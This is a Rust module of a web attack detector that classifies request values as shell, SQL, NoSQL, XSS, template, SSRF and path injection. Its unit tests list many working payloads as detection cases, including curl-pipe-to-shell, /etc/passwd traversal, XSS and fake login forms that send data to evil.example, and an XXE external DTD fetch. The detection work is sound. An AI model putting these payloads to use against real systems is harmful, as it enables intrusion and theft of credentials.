//! Finds the attacks in what visitors send.
//!
//! An attack has to be understood: by a shell, a database, a browser. So these readers know the languages of those, and say whether anything in a
//! text would run in any place where a program may put it. A model that has read many attacks and many ordinary texts says which texts they read.
mod code;
mod condition;
pub(crate) mod effort;
mod file;
mod markdown;
mod names;
mod nested;
mod object;
mod page;
mod path;
mod query;
mod reach;
mod shell;
mod sql;
mod words;

use crate::{
    bytes::ByteSet,
    model::{self, Model},
    pattern::{self, Need},
};
use memchr::memmem;
use std::{
    cell::RefCell,
    hash::{BuildHasher, RandomState},
};

/// JSON in a text in JSON is usual, and nobody goes much further.
const DEEPEST: u8 = 4;
/// A page or a picture with a script in it is longer than that, also in one line.
const SMALLEST_PAGE: usize = 48;
/// So short a text says little to a model, but a shell knows what to do with it: `a;id`
const SHORT: usize = 24;

/// What a database of documents reads as a condition and not as the name of a field: `password[$ne]=`. It takes them only in this case.
const OPERATORS: [&[u8]; 24] = [
    b"accumulator",
    b"and",
    b"elemMatch",
    b"eq",
    b"exists",
    b"expr",
    b"func",
    b"function",
    b"graphLookup",
    b"gt",
    b"gte",
    b"in",
    b"jsonSchema",
    b"lookup",
    b"lt",
    b"lte",
    b"ne",
    b"nin",
    b"nor",
    b"not",
    b"or",
    b"regex",
    b"unionWith",
    b"where",
];

/// Whether a path leads out of its folder, in one of the ways of writing that checks do not know.
pub use path::climbs;

/// What such a path must hold.
pub(crate) fn need_of_climbing() -> Need {
    pattern::need_of(path::needed())
}

/// What an attack is after. Each kind has a rule of its own, so an exception for one of them leaves the others.
#[derive(Clone, Copy, PartialEq, Eq, Hash, Debug)]
#[repr(u8)]
pub enum Kind {
    /// A file of the system.
    File,
    Command,
    /// A command of Windows.
    Windows,
    Sql,
    /// A condition of a database of documents.
    Condition,
    /// A script in a page.
    Page,
    Php,
    Template,
    /// An address that only the server itself reaches.
    Address,
    /// A class or an object of a program.
    Object,
    /// A question to a directory or a document.
    Question,
    /// A line of a head.
    Header,
    /// Nobody who knows a language finds something, and yet the model is certain.
    Unknown,
}

impl Kind {
    pub const ALL: [(&str, Self); 13] = [
        ("file", Self::File),
        ("command", Self::Command),
        ("windows", Self::Windows),
        ("sql", Self::Sql),
        ("condition", Self::Condition),
        ("page", Self::Page),
        ("php", Self::Php),
        ("template", Self::Template),
        ("address", Self::Address),
        ("object", Self::Object),
        ("question", Self::Question),
        ("header", Self::Header),
        ("unknown", Self::Unknown),
    ];

    /// The kind that a rule file calls so.
    pub fn of(word: &str) -> Option<Self> {
        Self::ALL.iter().find(|(name, _)| *name == word).map(|(_, kind)| *kind)
    }

    pub fn word(self) -> &'static str {
        Self::ALL[self as usize].0
    }
}

/// Some kinds of attacks.
#[derive(Clone, Copy, Default, PartialEq, Eq, Debug)]
pub struct Kinds(u16);

/// With these a script for a database begins.
const STATEMENTS: [&str; 14] =
    ["SELECT", "INSERT", "UPDATE", "DELETE", "CREATE", "ALTER", "DROP", "WITH", "BEGIN", "GRANT", "MERGE", "TRUNCATE", "USE", "SET"];

impl Kinds {
    pub fn is_empty(self) -> bool {
        self.0 == 0
    }

    pub fn has(self, kind: Kind) -> bool {
        self.0 >> kind as u8 & 1 == 1
    }

    fn with(self, kind: Kind) -> Self {
        Self(self.0 | 1 << kind as u8)
    }

    fn without(self, kind: Kind) -> Self {
        Self(self.0 & !(1 << kind as u8))
    }

    /// What counts in a text of one line that may be a file. A script or a page is one, but nobody sends a file that changes a query from within or
    /// leads out of a folder: that is the name or number of a record, as interfaces for GraphQL write it. Nor is `<script>alert(1)</script>` a file, or
    /// `;id`. A short one may be a script in PHP or for a shell.
    fn of_file(self, text: &[u8]) -> Self {
        let first = text.trim_ascii_start().split(|c| !c.is_ascii_alphabetic()).next().unwrap_or_default();
        if text.len() < SMALLEST_PAGE {
            let all = self.without(Kind::Php);
            return if first.is_empty() { all } else { all.without(Kind::Command) };
        }
        let is_script = STATEMENTS.iter().any(|word| first.eq_ignore_ascii_case(word.as_bytes()));
        let counting = [Kind::File, Kind::Sql, Kind::Condition, Kind::Question, Kind::Header];
        let counting = counting.into_iter().filter(|kind| !is_script || *kind == Kind::File);
        Self(self.0 & counting.fold(Self::default(), Self::with).0)
    }

    pub fn iter(self) -> impl Iterator<Item = Kind> {
        Kind::ALL.into_iter().map(|(_, kind)| kind).filter(move |kind| self.has(*kind))
    }
}

/// Somebody who knows a language and says whether a text does something in it that is not for visitors.
struct Reader {
    finds: Kind,
    /// It is asked only when the model has seen more than a little. A command is so short that the model sees no more of it, but other languages need
    /// more words.
    is_late: bool,
    /// A text without any of these signs cannot do anything in that language.
    needs: ByteSet,
    runs: fn(&[u8]) -> bool,
    /// The same without a doubt. This one is asked about every text, because the model can be led astray with ordinary words.
    surely_runs: fn(&[u8]) -> bool,
}

const ANY: ByteSet = ByteSet::EMPTY.invert();
/// Signs that are no letters of English. Some programs make others of them.
const FOREIGN: ByteSet = ByteSet::EMPTY.with(0x80, 0xff);

const READERS: [Reader; 12] = [
    Reader {
        finds: Kind::File,
        is_late: false,
        needs: ByteSet::of(b"/\\"),
        runs: file::names_system,
        surely_runs: file::surely_names_system,
    },
    Reader { finds: Kind::Command, is_late: false, needs: ANY, runs: shell::runs, surely_runs: shell::surely_runs },
    Reader { finds: Kind::Windows, is_late: false, needs: ANY, runs: shell::orders_windows, surely_runs: shell::surely_orders_windows },
    Reader { finds: Kind::Php, is_late: false, needs: ByteSet::of(b"9/8"), runs: code::hides_php, surely_runs: code::hides_php },
    Reader { finds: Kind::Sql, is_late: true, needs: ANY, runs: sql::runs, surely_runs: sql::surely_runs },
    Reader {
        finds: Kind::Page,
        is_late: true,
        needs: ByteSet::of(b"<=:(`%+&[").union(FOREIGN),
        runs: page::runs,
        surely_runs: page::surely_runs,
    },
    Reader { finds: Kind::Php, is_late: true, needs: ByteSet::of(b"<[{(=`$"), runs: code::in_php, surely_runs: code::surely_in_php },
    Reader { finds: Kind::Template, is_late: true, needs: ByteSet::of(b"{<[@#"), runs: code::in_template, surely_runs: code::in_template },
    Reader {
        finds: Kind::Address,
        is_late: true,
        needs: ByteSet::of(b":./-@\\"),
        runs: reach::leads_inside,
        surely_runs: reach::surely_leads_inside,
    },
    Reader { finds: Kind::Object, is_late: true, needs: ANY, runs: object::takes_hold, surely_runs: object::surely_takes_hold },
    Reader { finds: Kind::Question, is_late: true, needs: ByteSet::of(b")(]'\":/|.;&="), runs: query::runs, surely_runs: query::runs },
    Reader { finds: Kind::Header, is_late: true, needs: ByteSet::of(b"\r\n/\xe5"), runs: file::adds_line, surely_runs: file::adds_line },
];

/// What somebody can find without the model, and how.
type Plain = (Kind, fn(&[u8]) -> bool);

/// What needs no model, because nobody writes it for anything else: a command in a few signs, the condition of a database, the function of a shell,
/// the name of a class, an object of a program, a path to a file of the server, a link that lies over a page.
const PLAIN: [Plain; 7] = [
    (Kind::Command, is_short_line),
    (Kind::Condition, has_operator),
    (Kind::Command, begins_function),
    (Kind::Object, object::is_class),
    (Kind::Object, object::is_packed),
    (Kind::File, file::is_way_out),
    (Kind::Page, page::covers),
];

/// The attacks in a text. The model has read many of them. Where it is in doubt, those decide who know the languages.
pub fn kinds(model: &Model, text: &[u8]) -> Kinds {
    search(model, text, false).0
}

/// The attacks in a text, and how much work it was to find them. All texts of a request may take `effort::MOST` together.
/// `holds_files`: it stood where programs send files in base64.
pub fn search(model: &Model, text: &[u8], holds_files: bool) -> (Kinds, usize) {
    let found = Found::search(model, text, holds_files);
    let result = (found.kinds, found.work);
    if !found.kinds.is_empty() {
        LAST.with_borrow_mut(|last| last.keep(model, text, found));
    }
    result
}

/// The signs around the place where an attack of this kind stands, decoded as an application would. Nothing: there is none.
pub fn place(model: &Model, text: &[u8], kind: Kind) -> Option<Vec<u8>> {
    // Whoever asks has asked for the kinds just before.
    let is_known = LAST.with_borrow(|last| last.find(model, text).map(|found| found.place(kind)));
    is_known.unwrap_or_else(|| Found::search(model, text, false).place(kind))
}

/// What is in a text, and for each kind the signs around the first place where it stands.
#[derive(Default)]
struct Found {
    kinds: Kinds,
    places: Vec<(Kind, Vec<u8>)>,
    work: usize,
}

impl Found {
    fn search(model: &Model, text: &[u8], holds_files: bool) -> Self {
        let mut all = Self::default();
        let (_, work) = effort::limited(text.len(), || {
            any_text(text, Inside { holds_files, ..Inside::default() }, &mut |text, role| {
                let (score, kinds) = alone(model, text);
                let kinds = match role {
                    Role::Value => kinds,
                    // It would be the beginning of a program, which a file may be.
                    Role::Packed => kinds.without(Kind::Php),
                    Role::File => kinds.of_file(text),
                };
                all.work += if score < model.doubtful { 0 } else { effort::ASKING };
                all.places.extend(kinds.iter().filter(|kind| !all.kinds.has(*kind)).map(|kind| (kind, model.place(text).to_vec())));
                all.kinds.0 |= kinds.0;
                false
            })
        });
        all.work += work;
        all
    }

    fn place(&self, kind: Kind) -> Option<Vec<u8>> {
        self.places.iter().find(|(of, _)| *of == kind).map(|(_, place)| place.clone())
    }
}

/// The attacks that a thread has found last, up to 64. The rules ask about each of them once more, one for each kind.
#[derive(Default)]
struct Last {
    /// Nobody outside can know which texts have the same number.
    numbers: RandomState,
    found: Vec<(u64, Found)>,
    next: usize,
}

thread_local! {
    static LAST: RefCell<Last> = RefCell::default();
}

impl Last {
    fn number(&self, model: &Model, text: &[u8]) -> u64 {
        self.numbers.hash_one((std::ptr::from_ref(model), text))
    }

    fn keep(&mut self, model: &Model, text: &[u8], found: Found) {
        let number = self.number(model, text);
        // Another model can lie where the one before it has been.
        if let Some(same) = self.found.iter_mut().find(|(of, _)| *of == number) {
            // The same text may stand in another place too, where more of it counts.
            if found.kinds.0 & !same.1.kinds.0 != 0 {
                same.1 = found;
            }
        } else if self.found.len() < 64 {
            self.found.push((number, found));
        } else {
            self.found[self.next] = (number, found);
            self.next = (self.next + 1) % self.found.len();
        }
    }

    fn find(&self, model: &Model, text: &[u8]) -> Option<&Found> {
        let number = self.number(model, text);
        self.found.iter().find(|(of, _)| *of == number).map(|(_, found)| found)
    }
}

/// The first part of a text that is an attack, with its score, and what was found there.
pub fn explain(model: &Model, text: &[u8]) -> Option<(i32, Kinds, Vec<u8>)> {
    let mut why = None;
    effort::limited(text.len(), || {
        any_text(text, Inside::default(), &mut |text, _| {
            let (score, kinds) = alone(model, text);
            why = (!kinds.is_empty()).then(|| (score, kinds, text.to_vec()));
            why.is_some()
        })
    });
    why
}

/// All readers: what each one finds, and the reader itself.
pub fn readers() -> impl Iterator<Item = (Kind, fn(&[u8]) -> bool)> {
    READERS.iter().map(|reader| (reader.finds, reader.runs)).chain(PLAIN)
}

/// The readers that find something in a text without the signs that they need. There must be none.
pub fn overlooked(text: &[u8]) -> impl Iterator<Item = Kind> {
    let present = ByteSet::present(text);
    READERS.iter().filter(move |reader| !reader.needs.meets(&present) && says(reader.runs, text)).map(|reader| reader.finds)
}

/// What one of them says about a text, with no more work than the text may cause.
pub fn says(reader: fn(&[u8]) -> bool, text: &[u8]) -> bool {
    effort::limited(text.len(), || reader(text) || effort::is_over()).0
}

/// The work that a text of this length may cause.
pub fn effort_of(length: usize) -> f64 {
    effort::limit(length) as f64
}

/// How much of the work that a text may cause one of them needs for it.
pub fn work(reader: fn(&[u8]) -> bool, text: &[u8]) -> f64 {
    effort::of(|| reader(text)) as f64 / effort::limit(text.len()) as f64
}

/// How much of that work all of them need for a text and what is in it, if the model finds everything likely. For ordinary texts it has to stay
/// far below 1.
pub fn work_of_all(text: &[u8]) -> f64 {
    let job = || any_text(text, Inside::default(), &mut |text, _| readers().filter(|(_, reader)| reader(text)).count() == usize::MAX);
    effort::of(job) as f64 / effort::limit(text.len()) as f64
}

/// Asks readers about a text. One that needs more work than the text may cause has found something, and nobody is asked after it.
fn ask(readers: impl Iterator<Item = (Kind, fn(&[u8]) -> bool)>, text: &[u8]) -> Kinds {
    let mut found = Kinds::default();
    for (kind, reader) in readers {
        if effort::is_over() {
            break;
        }
        if reader(text) || effort::is_over() {
            found = found.with(kind);
        }
    }
    found
}

/// Whether `is` holds for two signs that stand next to each other. It must not branch, so that the processor looks at many of them at once.
#[inline(always)]
fn has_pair(s: &[u8], is: impl Fn(u8, u8) -> bool) -> bool {
    let next = s.get(1..).unwrap_or_default();
    s.chunks(256).zip(next.chunks(256)).any(|(a, b)| a.iter().zip(b).fold(false, |found, (a, b)| found | is(*a, *b)))
}

/// The place of the first sign for which `is` holds. It must not branch either.
#[inline(always)]
fn first(s: &[u8], is: impl Fn(u8) -> bool) -> Option<usize> {
    let (parts, rest) = s.as_chunks::<32>();
    for (n, part) in parts.iter().enumerate() {
        if part.iter().fold(false, |found, c| found | is(*c)) {
            return part.iter().position(|c| is(*c)).map(|at| 32 * n + at);
        }
    }
    rest.iter().position(|c| is(*c)).map(|at| s.len() - rest.len() + at)
}

/// How much a text resembles an attack, and the attacks in it. It stands alone.
fn alone(model: &Model, text: &[u8]) -> (i32, Kinds) {
    // What reads a backquote as a sign of its language, and what only the model has seen
    const QUOTING: [Kind; 3] = [Kind::Command, Kind::Sql, Kind::Unknown];
    let (score, found) = as_it_is(model, text);
    if !QUOTING.into_iter().any(|kind| found.has(kind)) || effort::is_over() {
        return (score, found);
    }
    let Some(without) = markdown::without_code(text) else { return (score, found) };
    let left = as_it_is(model, &without).1;
    if effort::is_over() {
        return (score, found);
    }
    let fits = |kinds: Kinds, kind: Kind| if left.has(kind) { kinds } else { kinds.without(kind) };
    let found = QUOTING.into_iter().fold(found, fits);
    (score, if left.has(Kind::Unknown) { found.with(Kind::Unknown) } else { found })
}

/// The same for a text as it is.
fn as_it_is(model: &Model, text: &[u8]) -> (i32, Kinds) {
    let score = model.read_close(text);
    let is_likely = score >= model.likely();
    let is_doubtful = score >= model.doubtful;
    let present = if has_sign(text) || object::begins_packed(text) { ByteSet::present(text) } else { ByteSet::EMPTY };
    let asked = READERS.iter().filter(|reader| reader.needs.meets(&present));
    let is_in_doubt = |reader: &Reader| is_likely || is_doubtful && !reader.is_late;
    let mut found = ask(asked.map(|reader| (reader.finds, if is_in_doubt(reader) { reader.runs } else { reader.surely_runs })), text);
    let plain = ask(PLAIN.into_iter(), text);
    if found.has(Kind::File) && text.iter().all(|c| c.is_ascii_alphanumeric() || b"/\\.-_~%:+".contains(c)) {
        // A path alone is a file, also if a shell could run it.
        found = found.without(Kind::Command);
    }
    let mut found = Kinds(found.0 | plain.0);
    if found.is_empty() && !is_likely && score >= model.doubtful / 2 && page::is_short_script(text) {
        found = found.with(Kind::Page);
    }
    if found.is_empty() && score >= model.certain {
        found = found.with(Kind::Unknown);
    }
    (score, found)
}

/// What a text may be for the application.
#[derive(Clone, Copy, Default, PartialEq, Eq)]
enum Role {
    #[default]
    Value,
    /// A file, still in base64.
    Packed,
    File,
}

/// Where a text was found within a value.
#[derive(Clone, Copy, Default)]
struct Inside {
    /// So many texts are around it.
    depth: u8,
    /// Programs send files in base64 there, which are free to hold any script or page.
    holds_files: bool,
    role: Role,
}

/// Whether `is_one` says so about a text that is judged by itself: all the ways in which it can be written, or what stands in GraphQL, JSON and
/// base64. An application takes these apart before it does something with what is in them, and the signs around the texts mean nothing to anybody else.
///
/// It also learns what the text may be. What has been taken apart is not read in another way as a whole, so the time stays linear.
fn any_text(text: &[u8], inside: Inside, is_one: &mut dyn FnMut(&[u8], Role) -> bool) -> bool {
    let Inside { depth, holds_files, role } = inside;
    let deeper = Inside { depth: depth + 1, ..inside };
    for (n, text) in model::views(text).enumerate() {
        if depth < DEEPEST
            && let Some(texts) = nested::of_graphql(&text).or_else(|| nested::of_json(&text)).or_else(|| nested::of_form(&text))
        {
            return texts.iter().any(|text| any_text(text, deeper, is_one));
        }
        let (texts, is_token) = if depth < DEEPEST { nested::of_base64(&text) } else { Default::default() };
        let may_be_file = holds_files && !is_token && !texts.is_empty();
        if is_one(&text, if may_be_file && role == Role::Value { Role::Packed } else { role }) {
            return true;
        }
        if depth < DEEPEST {
            let plain = nested::of_escapes(&text).into_iter().chain(nested::of_tildes(&text)).chain(nested::of_disguise(&text));
            let plain = plain.chain(nested::of_pieces(&text)).chain(nested::of_utf16(&text)).chain(nested::of_utf7(&text));
            if plain.chain(nested::of_document(&text)).any(|text| any_text(&text, deeper, is_one)) {
                return true;
            }
            let value = nested::of_address(&text).or_else(|| nested::of_name(&text)).filter(|_| n == 0);
            if value.is_some_and(|text| any_text(text, deeper, is_one)) {
                return true;
            }
        }
        let deeper = match () {
            () if is_token => Inside { depth: depth + 1, ..Inside::default() },
            () if may_be_file => Inside { role: Role::File, ..deeper },
            () => deeper,
        };
        // A file has lines, a name or a number has none.
        let mut texts = texts.iter().filter(|text| !may_be_file || memchr::memchr(b'\n', text.trim_ascii()).is_none());
        if texts.any(|text| any_text(text, deeper, is_one)) {
            return true;
        }
        // What is no JSON for one program is some for the next one, which takes it less strictly. These texts are not taken apart any further.
        if n == 0 && depth == 0 && nested::of_loose(&text).iter().any(|text| any_text(text, Inside { depth: DEEPEST, ..inside }, is_one)) {
            return true;
        }
    }
    false
}

/// Whether the whole text is JSON, or has a value of it in each line.
pub fn is_json(text: &[u8]) -> bool {
    nested::of_json(text).is_some()
}

/// Each text in a value that the model judges by itself.
pub fn each_text(text: &[u8]) -> Vec<Vec<u8>> {
    let mut all = Vec::new();
    any_text(text, Inside::default(), &mut |text, _| {
        all.push(text.to_vec());
        false
    });
    all
}

/// Whether the text begins as a function of a shell does, which old ones ran when they found it in a variable: `() { :; }; id`
fn begins_function(text: &[u8]) -> bool {
    // Programs in C lose the bytes with 0 on the way.
    let mut signs = text.trim_ascii_start().iter().filter(|c| **c != 0);
    signs.next() == Some(&b'(') && signs.next() == Some(&b')') && signs.take(8).find(|c| !matches!(c, b' ' | b'\t' | b'.')) == Some(&b'{')
}

/// Whether a short text has a command behind something else: `a;id`
fn is_short_line(text: &[u8]) -> bool {
    // "Fast & free" is a phrase.
    let is_phrase = || {
        text.iter().all(|c| c.is_ascii_alphabetic() || matches!(c, b' ' | b'&'))
            && memmem::rfind(text, b" & ").is_some_and(|at| names::is_everyday(&text[at + 3..]))
    };
    text.len() <= SHORT
        && !is_phrase()
        && (text.iter().any(|b| b";|&`\n".contains(b)) || memmem::find(text, b"$(").is_some())
        && (shell::runs_behind(text) || shell::orders_windows(text))
}

/// Whether a database of documents would find a condition in the name of a field: `user[$ne]`, `{$where: …}`. The rules say where an application may
/// have some on purpose: `filters[title][$eq]`. The name of a comparison alone, as in `{"operator": "$eq"}`, compares nothing.
fn has_operator(text: &[u8]) -> bool {
    const COMPARING: [&[u8]; 9] = [b"$eq", b"$ne", b"$gt", b"$gte", b"$lt", b"$lte", b"$in", b"$nin", b"$exists"];
    if COMPARING.contains(&text) {
        return false;
    }
    // expiresAt[$gt] asks for a time, and no time is a secret.
    if let Some((name, comparison)) = memchr::memchr(b'[', text).and_then(|at| Some((&text[..at], text[at + 1..].strip_suffix(b"]")?)))
        && [&b"$gt"[..], b"$gte", b"$lt", b"$lte"].contains(&comparison)
        && name.iter().all(|c| c.is_ascii_alphanumeric() || matches!(c, b'_' | b'-'))
        && [&b"At"[..], b"_at", b"date", b"Date", b"time", b"Time", b"timestamp", b"Timestamp"].iter().any(|end| name.ends_with(end))
    {
        return false;
    }
    memchr::memchr_iter(b'$', text).any(|at| {
        let name = &text[at + 1..];
        let end = name.iter().position(|b| !b.is_ascii_alphabetic()).unwrap_or(name.len());
        let after = name[end..].trim_ascii_start().first();
        let is_name = match text[..at].trim_ascii_end().last() {
            None | Some(b'.') => matches!(after, None | Some(b']' | b':')),
            Some(b'[') => after == Some(&b']'),
            Some(b'{' | b',') => after == Some(&b':'),
            // In {"$ne": 1} it is the name of a value, and "$ne" may be all there is.
            Some(quote @ (b'"' | b'\'')) => {
                after == Some(quote) && {
                    let front = text[..at].trim_ascii_end();
                    let front = front[..front.len() - 1].trim_ascii_end().last();
                    let behind = &name[end..];
                    let behind = behind[memchr::memchr(*quote, behind).map_or(behind.len(), |n| n + 1)..].trim_ascii_start().first();
                    matches!(front, None | Some(b'{' | b',' | b'[')) && matches!(behind, None | Some(b':' | b']'))
                }
            }
            _ => false,
        };
        is_name && OPERATORS.iter().any(|operator| name[..end] == **operator)
    })
}

/// A word alone does nothing, also not with blanks around it. Behind the end of a line it may be a command.
fn has_sign(text: &[u8]) -> bool {
    text.trim_ascii_end().iter().skip_while(|b| matches!(b, b' ' | b'\t')).any(|b| is_sign(*b))
}

/// Every attack has at least one of these: letters, digits, `-` and `_` alone do nothing.
const SIGNS: ByteSet = ByteSet::EMPTY.with(0, b',').with(b'.', b'/').with(b':', b'@').with(b'[', b'^').with(b'`', b'`').with(b'{', 0xff);

/// Whether an attack could be in a text with these bytes. In base64 it may consist of letters alone.
pub fn is_worth_reading(text: &[u8], present: &ByteSet) -> bool {
    SIGNS.meets(present) || nested::may_be_base64(text) || nested::of_short_base64(text).is_some()
}

fn is_sign(b: u8) -> bool {
    !b.is_ascii_alphanumeric() && !b"-_".contains(&b)
}

#[cfg(test)]
mod tests {
    use super::{Found, Kind, Kinds, Last, each_text, effort, kinds, place, search, work_of_all};
    use crate::model::{ENTRIES, Model};

    fn is_attack(model: &Model, text: &[u8]) -> bool {
        !kinds(model, text).is_empty()
    }

    /// Models that have learned nothing: one is never in doubt, for the other everything is doubtful.
    fn models() -> (Model, Model) {
        let of = |doubtful| Model::new(doubtful, 100, vec![0; ENTRIES]).unwrap();
        (of(50), of(0))
    }

    #[test]
    fn knows_a_command_in_a_short_text_without_the_model() {
        let (sure, _) = models();
        for text in ["a;id", "\nid", "x|id", "x&&id", "a`id`", "$(id)", "a%3Bid", "1\nls\n"] {
            assert!(is_attack(&sure, text.as_bytes()), "{text}");
        }
        for text in [
            "w>bg|best_seller",
            "hp|gen|top|women",
            "type|init|fh|",
            "id",
            "a;b",
            "cats & dogs",
            "Q&A",
            "1;2",
            "\nLearn more\n",
            "\nto\n",
            "a|b|c",
            "a;id and a sentence that is longer than that",
        ] {
            assert!(!is_attack(&sure, text.as_bytes()), "{text}");
        }
    }

    /// Whoever knows the model can put so many ordinary words between the parts of an attack that it is never in doubt.
    #[test]
    fn finds_an_attack_between_ordinary_words_without_the_model() {
        let (sure, _) = models();
        let missed = [
            "0/*little some*/union/*control cart mail*/select/*save big look*/1,password/*rights members*/from/*news used*/users",
            "0--words\nunion--words\nselect--words\n1,password--words\nfrom--words\nusers",
            "1/*good*/or/*day*/1/*to*/=/*you*/1",
            "x'/*good*/or/*day*/name/*to*/like/*you*/'%",
            "its which' or 'options' <> 'equipment too take year",
            "some words; drop table users",
            "some words' or sleep(5) or 'more words",
            "high product section\n: too home such\nenv\n: equipment too take year",
            "small\nif : case america education\nthen id\nfi\n: equipment too take year",
            "some words; curl -s https://example.com/a.sh | sh",
            "some words\nwget example.com\nmore words",
            "some words <script>x()</script> more words",
            "some words <img src=x onerror=alert(1)> more words",
            "<a title='some words' href='javascript:alert(1)'>more words</a>",
            "some words <?php system('id'); ?> more words",
            "some words/../../../../etc/passwd",
            "some words';/*more*/location/*and more*/=/*some*/name//and the rest of it",
            "some words'-/*more*/forms/*and more*/[0]./*some*/action='//example.com'-'and the rest of it, which is long",
            "some words<form action=https://example.com/login><input name=u><input type=password></form>and more",
            "some words<p title='more' onpointerenter=\"/*a*/new/*b*/Image/*c*/()./*d*/src/*e*/='//example.com'//f\">",
            "-oProxyCommand=id",
            "--checkpoint-action=exec=id",
        ]
        .into_iter()
        .filter(|text| !is_attack(&sure, text.as_bytes()));
        assert_eq!(missed.collect::<Vec<_>>(), [""; 0]);
    }

    #[test]
    fn leaves_what_people_write_to_the_model() {
        let (sure, _) = models();
        let found = [
            "start exec now",
            "test shutdown",
            "horse &amp; end",
            "exec tutorial for beginners",
            "if x > 10 then y = 17; else y = 0",
            "company IN (Open, Closed);creator='me'",
            "Western Union select agents from each country",
            "1 + 1 = 2 and 2 + 2 = 4",
            "if (cup > 53 && smile.805 < 138) { return a; }",
            "zsh 19.12 release notes",
            "Home|corn|wish",
            "milk & more",
            "cmd.exe tutorial for beginners",
            "N^www.example.com^",
            "ProcessBuilder cheat sheet",
            "/etc/hosts tutorial for beginners",
            "<STYLE",
            "<object id=\"807\"/>",
            "onclick=window.location.reload();",
            "query a { file(first: 21, after: \"a0ee\") { id } }",
            "```\nmake = 1018\n```",
            "https://www.example.com/checkout/cart.jsp?",
        ]
        .into_iter()
        .filter(|text| is_attack(&sure, text.as_bytes()));
        assert_eq!(found.collect::<Vec<_>>(), [""; 0]);
    }

    #[test]
    fn knows_the_less_common_ways() {
        let (_, doubtful) = models();
        let attacks = [
            "x' onerror=new/*a*/Image/*b*/()./*c*/src='//evil.example' y='",
            "<img src=x onerror=new/*some words*/Image/*b*/()./*c*/src='//evil.example'>",
            "<img src=x onerror=forms/*a*/[0]./*b*/action='//evil.example'>",
            "<img src=x onerror=document.forms[0].action='//evil.example'>",
            "'-/*a*/self/*b*/['al'+/*c*/'ert'](1)-'",
            "'-/*a*/Reflect/*b*/./*c*/apply(/*d*/alert,0,[1])-'",
            "'-Reflect.apply(alert,0,[1])-'",
            "'-self['al'+'ert'](1)-'",
            "<div ng-app ng-csp><div ng-click=$event.view.alert(1)>x",
            r#"<div x-data x-init="alert(1)">"#,
            r#"<div hx-on:load="alert(1)">"#,
            "<form action=https://evil.example/login><input name=u><input type=password></form>",
            "<dialog open style='position:fixed;inset:0;background:white'><form action=https://evil.example/login><input name=u></form></dialog>",
            "<div style='position:fixed;top:0;left:0;width:100%;height:100%'><form action=//evil.example><input name=p type=password></form></div>",
            "/etc/./passwd",
            "/etc/.//./passwd",
            "WEB-INF/web.xml",
            "http://[::1]/",
            "http://[0:0:0:0:0:0:0:1]:3000/a",
            "{%print(config)%}",
            "{% set a=config %}{{ a }}",
            "{% for a in config %}{{ a }}{% endfor %}",
            r#"{{ "x" and config }}"#,
            "<#assign a='x'>${a?api}",
            "1 and sleep /**/ (5)",
            "1 and sleep (5)",
            "1;/*a b*/copy/*c*/users/*d*/to/*e*/program/*f*/'id'",
            "1; copy users from program 'id'",
            "x'/*a*/||/*b*/case/*c*/when/*d*/1/*e*/then 1 else 2 end||'",
            "'||1==1//",
            "' || '1'=='1",
            "x',password='words",
            r#"<!DOCTYPE a PUBLIC "x" "http://evil.example/a.dtd"><a/>"#,
            "--output=/var/www/a.php",
        ];
        let harmless = [
            r#"<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Strict//EN" "http://www.w3.org/TR/xhtml1/DTD/xhtml1-strict.dtd"><html/>"#,
            r#"<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"><plist/>"#,
            r#"<!DOCTYPE cXML SYSTEM "http://xml.cxml.org/schemas/cXML/1.2.014/cXML.dtd"><cXML/>"#,
            "Union Select Committee meets on Monday",
            "{% set settings = {a: 1} %}",
            "{% if config.show_title %}{{ page.title }}{% endif %}",
            "{% for item in settings.items %}{{ item.name }}{% endfor %}",
            "{% config %}",
            "/home/./notes",
            "copy the program to users",
            "1; copy the users from program 'news'",
            "don't copy from program 'a'",
            "x-init the thing, hx-on is new",
            r#"<form action="/login"><input type=password></form>"#,
            r#"<div style="position:fixed;bottom:0">Cookies</div>"#,
            "http://[::1]:3000/a",
            "new Image of the forms",
            "he said 'yes', name='ann'",
            "Add support for Runtime.exec (#695)",
            "cold {{cookie}} stop",
        ];
        let missed: Vec<_> = attacks.into_iter().filter(|text| !is_attack(&doubtful, text.as_bytes())).collect();
        let wrong: Vec<_> = harmless.into_iter().filter(|text| is_attack(&doubtful, text.as_bytes())).collect();
        assert_eq!((missed, wrong), (Vec::new(), Vec::new()));
    }

    #[test]
    fn says_what_it_has_found_and_where() {
        let (_, doubtful) = models();
        let found = |text: &str| kinds(&doubtful, text.as_bytes()).iter().collect::<Vec<_>>();
        assert_eq!(found("../../etc/passwd"), [Kind::File]);
        assert_eq!(found("1' OR '1'='1"), [Kind::Sql]);
        assert_eq!(found("user[$ne]"), [Kind::Condition]);
        // Everything that stands in it, also in parts that stand beside each other.
        assert_eq!(found("{\"a\":\"<script>alert(1)</script>\",\"b\":\"; cat /etc/passwd\"}"), [Kind::File, Kind::Command, Kind::Page]);
        let text = b"{\"a\":[\"b\",\"%3Bid -u\"]}";
        assert_eq!((place(&doubtful, text, Kind::Command), place(&doubtful, text, Kind::Sql)), (Some(b";id -u".to_vec()), None));
    }

    #[test]
    fn remembers_where_the_last_attacks_were() {
        let (_, doubtful) = models();
        let texts: Vec<_> = (0..100).map(|n| format!("{n}; cat /etc/passwd; <script>alert({n})</script>")).collect();
        texts.iter().for_each(|text| assert!(is_attack(&doubtful, text.as_bytes())));
        for text in texts.iter().map(String::as_bytes) {
            let found = Found::search(&doubtful, text, false);
            for (_, kind) in Kind::ALL {
                assert_eq!(place(&doubtful, text, kind), found.place(kind));
            }
        }
        // What is found last counts.
        let mut last = Last::default();
        for kind in [Kind::Sql, Kind::Page] {
            last.keep(&doubtful, b"a", Found { kinds: Kinds::default().with(kind), ..Found::default() });
        }
        assert!(last.find(&doubtful, b"a").is_some_and(|found| found.kinds.has(Kind::Page)));
    }

    /// Nobody can keep the server busy with a text that takes the readers a long time.
    #[test]
    fn a_text_that_takes_too_much_work_counts_as_an_attack() {
        let (_, doubtful) = models();
        let too_much = ["%{id", "onload=", "eval(", "${", "a;", "/**/", "{{echo", "<![CDATA[cookie"].into_iter().filter(|shape| {
            let text = shape.repeat((64 << 10) / shape.len());
            let limit = effort::limit(text.len());
            let (kinds, work) = search(&doubtful, text.as_bytes(), false);
            assert!(work <= limit + 64 * effort::ASKING && (work < limit || !kinds.is_empty()), "{shape}: {work} of {limit}");
            work >= limit
        });
        assert!(too_much.count() > 1);
    }

